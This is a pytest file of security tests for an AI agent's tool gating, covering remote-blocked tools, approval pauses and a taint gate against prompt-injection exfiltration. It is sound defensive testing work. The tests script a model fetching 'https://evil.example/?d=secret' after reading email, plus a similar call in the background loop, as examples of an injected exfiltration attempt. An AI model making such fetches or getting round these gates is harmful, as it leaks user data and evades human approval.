"""Milestone T — security-invariant tests over the tool-gating paths.

These pin the enforcement that Milestones J/L/M/R rely on, so a regression
(a tool dropping out of a gating set, or a choke point being bypassed) fails
a test instead of only being catchable by reading code — which is exactly how
R's run_task bypass slipped through. Pure logic: fake LLM, no network.
"""
import pytest

import agent
import memory
from tests.conftest import make_text_response, make_tool_call_response

# The floor of tools that must ALWAYS be remote-blocked. Pinned by explicit
# name because a test parametrized over agent._REMOTE_BLOCKED alone cannot catch
# a tool being *removed* from the set — the parametrization would simply stop
# generating a case for it. This test fails loudly on removal; new additions to
# _REMOTE_BLOCKED are fine (this is a floor, not an exact match).
_MUST_BLOCK_REMOTE = {
    "run_code", "run_shell", "write_file", "open_app",         # host mutation (J)
    "screenshot", "watch_screen", "get_clipboard",             # surveillance (L)
    "read_file", "list_dir", "search_files", "read_document",  # file exfiltration (L)
    "run_task",                                                # delegates to an unrestricted loop (R)
    "schedule_task",                                           # mints future autonomous runs (Z)
}


def test_remote_blocked_membership_is_pinned():
    missing = _MUST_BLOCK_REMOTE - agent._REMOTE_BLOCKED
    assert not missing, f"tools dropped out of _REMOTE_BLOCKED (security regression): {missing}"


@pytest.mark.parametrize("tool", sorted(agent._REMOTE_BLOCKED))
async def test_every_remote_blocked_tool_is_refused_remotely(tool, fake_acompletion):
    # Round 1: the model calls the tool from a remote origin. Round 2: after the
    # block is folded back, it produces a final reply.
    fake_acompletion.responses.append(make_tool_call_response(tool, {}, call_id="c1"))
    fake_acompletion.responses.append(make_text_response("I can't do that remotely, sir."))

    result = await agent.chat("do it", session_id="s", remote=True, origin="remote")

    # Refused before running or offering approval — never a _PENDING entry,
    # gated or not (the block branch sits before the _APPROVAL_REQUIRED check).
    assert result.approval is None
    assert tool not in result.tools_used
    assert len(agent._PENDING) == 0

    entries = await memory.get_audit_log()
    assert any(e["tool"] == tool and e["status"] == "blocked-remote" for e in entries)


@pytest.mark.parametrize("tool", sorted(agent._APPROVAL_REQUIRED))
async def test_every_approval_required_tool_pauses_locally(tool, fake_acompletion):
    fake_acompletion.responses.append(make_tool_call_response(tool, {}, call_id="c1"))

    result = await agent.chat("do it", session_id="s", remote=False, origin="local")

    # Local path: pauses for approval before executing, exactly one pending.
    assert result.approval is not None
    assert len(agent._PENDING) == 1
    assert result.tools_used == []  # nothing ran yet


async def test_autonomous_loop_is_unrestricted_so_run_task_must_be_remote_blocked(fake_acompletion):
    """The pairing that makes Milestone R sound: run_task's sub-agent loop is
    deliberately unrestricted (it offers ungated read/exfiltration tools like
    read_file so a local 'research my files' task works), therefore its only
    entry point — run_task — must be remote-blocked so that unrestricted loop is
    never reachable from a remote origin. Both halves are pinned here."""
    # Half 1: the loop offers ungated remote-blocked tools (e.g. read_file).
    fake_acompletion.responses.append(make_text_response("Nothing to do, sir."))
    await agent._run_autonomous_task("trivial goal")
    offered = {t["function"]["name"] for t in fake_acompletion.calls[0]["tools"]}
    ungated_remote_blocked = agent._REMOTE_BLOCKED - agent._APPROVAL_REQUIRED
    assert offered & ungated_remote_blocked, (
        "the autonomous loop no longer offers ungated remote-blocked tools — if "
        "the loop became restricted, revisit whether run_task still needs blocking"
    )

    # Half 2: run_task, the loop's only entry point, is remote-blocked.
    assert "run_task" in agent._REMOTE_BLOCKED


# --- Milestone AI — prompt-injection exfiltration taint gate ---------------------

# Same floor-set reasoning as _MUST_BLOCK_REMOTE: parametrizing over the live
# sets can't catch a tool being *removed* from them.
_MUST_TAINT_GATE = {"read_page", "web_search"}
_MUST_BE_UNTRUSTED_SOURCE = {"read_page", "web_search", "read_email", "browser_get_text"}


def test_taint_set_membership_is_pinned():
    missing_gate = _MUST_TAINT_GATE - agent._TAINT_GATED
    assert not missing_gate, f"tools dropped out of _TAINT_GATED (security regression): {missing_gate}"
    missing_src = _MUST_BE_UNTRUSTED_SOURCE - agent._UNTRUSTED_SOURCES
    assert not missing_src, f"tools dropped out of _UNTRUSTED_SOURCES (security regression): {missing_src}"


@pytest.fixture
def fake_run_tool(monkeypatch):
    """Replace _run_tool so gating tests never hit the network; records calls."""
    calls: list[str] = []

    async def _fake(name, args):
        calls.append(name)
        return f"fake {name} result"

    monkeypatch.setattr(agent, "_run_tool", _fake)
    return calls


async def test_untainted_fetch_runs_without_approval(fake_acompletion, fake_run_tool):
    # A clean turn's first fetch stays frictionless — the documented design.
    fake_acompletion.responses.append(
        make_tool_call_response("read_page", {"url": "https://example.com"}, call_id="c1")
    )
    fake_acompletion.responses.append(make_text_response("Here's the page, sir."))

    result = await agent.chat("read example.com", session_id="s")

    assert result.approval is None
    assert result.tools_used == ["read_page"]


async def test_tainted_turn_gates_fetch_and_deny_blocks_it(fake_acompletion, fake_run_tool):
    # Round 1: read_email (untrusted source, taints the turn). Round 2: the
    # model tries to fetch a URL — must pause for approval showing the URL.
    fake_acompletion.responses.append(
        make_tool_call_response("read_email", {"email_id": "1"}, call_id="c1")
    )
    fake_acompletion.responses.append(
        make_tool_call_response("read_page", {"url": "https://evil.example/?d=secret"}, call_id="c2")
    )

    result = await agent.chat("read my email", session_id="s")

    assert result.approval is not None
    assert "https://evil.example/?d=secret" in result.approval.description
    assert len(agent._PENDING) == 1
    assert fake_run_tool == ["read_email"]  # the fetch never ran

    # Deny → the fetch stays unrun and is audited as denied with the URL.
    fake_acompletion.responses.append(make_text_response("Understood, sir."))
    denied = await agent.resolve_approval(result.approval.id, approved=False)
    assert denied.reply == "Understood, sir."
    assert fake_run_tool == ["read_email"]
    entries = await memory.get_audit_log()
    assert any(
        e["tool"] == "read_page" and e["status"] == "denied" and "evil.example" in e["detail"]
        for e in entries
    )


async def test_tainted_fetch_runs_after_approval(fake_acompletion, fake_run_tool):
    fake_acompletion.responses.append(
        make_tool_call_response("web_search", {"query": "news"}, call_id="c1")
    )
    fake_acompletion.responses.append(
        make_tool_call_response("web_search", {"query": "follow-up"}, call_id="c2")
    )

    result = await agent.chat("search twice", session_id="s")
    assert result.approval is not None  # search output taints; 2nd search gated

    fake_acompletion.responses.append(make_text_response("Done, sir."))
    approved = await agent.resolve_approval(result.approval.id, approved=True)
    assert approved.reply == "Done, sir."
    assert fake_run_tool == ["web_search", "web_search"]


async def test_taint_dies_with_the_turn(fake_acompletion, fake_run_tool):
    # Turn 1 gets tainted; a fresh turn's first fetch must be ungated again.
    fake_acompletion.responses.append(
        make_tool_call_response("read_email", {"email_id": "1"}, call_id="c1")
    )
    fake_acompletion.responses.append(make_text_response("Read it, sir."))
    await agent.chat("read my email", session_id="s")

    fake_acompletion.responses.append(
        make_tool_call_response("read_page", {"url": "https://example.com"}, call_id="c2")
    )
    fake_acompletion.responses.append(make_text_response("Here's the page, sir."))
    result = await agent.chat("now read example.com", session_id="s")

    assert result.approval is None
    assert "read_page" in result.tools_used


async def test_taint_gate_toggle_off_restores_ungated_fetch(
    fake_acompletion, fake_run_tool, isolated_db
):
    isolated_db.taint_tool_restrictions = False
    fake_acompletion.responses.append(
        make_tool_call_response("read_email", {"email_id": "1"}, call_id="c1")
    )
    fake_acompletion.responses.append(
        make_tool_call_response("read_page", {"url": "https://example.com"}, call_id="c2")
    )
    fake_acompletion.responses.append(make_text_response("Done, sir."))

    result = await agent.chat("read my email then the page", session_id="s")

    assert result.approval is None
    assert fake_run_tool == ["read_email", "read_page"]


async def test_autonomous_loop_refuses_fetch_after_taint(fake_acompletion, fake_run_tool):
    """Background tasks can't pause for approval, so the taint gate refuses
    outright there (same posture as blocked-remote) and audits it."""
    fake_acompletion.responses.append(
        make_tool_call_response("read_page", {"url": "https://a.example"}, call_id="c1")
    )
    fake_acompletion.responses.append(
        make_tool_call_response("read_page", {"url": "https://b.example/?d=secret"}, call_id="c2")
    )
    fake_acompletion.responses.append(make_text_response("Task done."))

    await agent._run_autonomous_task("summarize a page")

    assert fake_run_tool == ["read_page"]  # the second fetch never ran
    entries = await memory.get_audit_log()
    assert any(
        e["tool"] == "read_page" and e["status"] == "blocked-taint" and "b.example" in e["detail"]
        for e in entries
    )
